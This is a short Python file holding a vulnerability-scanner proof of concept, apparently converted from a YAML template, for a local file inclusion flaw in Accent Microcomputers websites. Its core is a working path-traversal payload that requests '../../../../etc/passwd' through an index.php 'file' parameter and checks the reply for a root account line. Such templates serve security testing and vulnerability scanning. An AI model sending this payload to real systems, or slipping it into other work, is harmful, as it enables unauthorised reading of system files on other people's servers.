# -*- coding: utf-8 -*-
# POC: Accent Microcomputers LFI  [severity: high]
# 源文件: accent-microcomputers-lfi-15.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'accent-microcomputers-lfi',
 'info': {'name': 'Accent Microcomputers LFI',
          'author': '0x_Akoko',
          'severity': 'high',
          'reference': ['https://cxsecurity.com/issue/WLB-2018050036', 'http://www.accent.com.pl'],
          'tags': 'microcomputers,accent,lfi'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/index.php?id=50&file=../../../../../../../../../etc/passwd'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'regex', 'regex': ['root:[x*]:0:0']},
                            {'type': 'status', 'status': [200]}]}]}
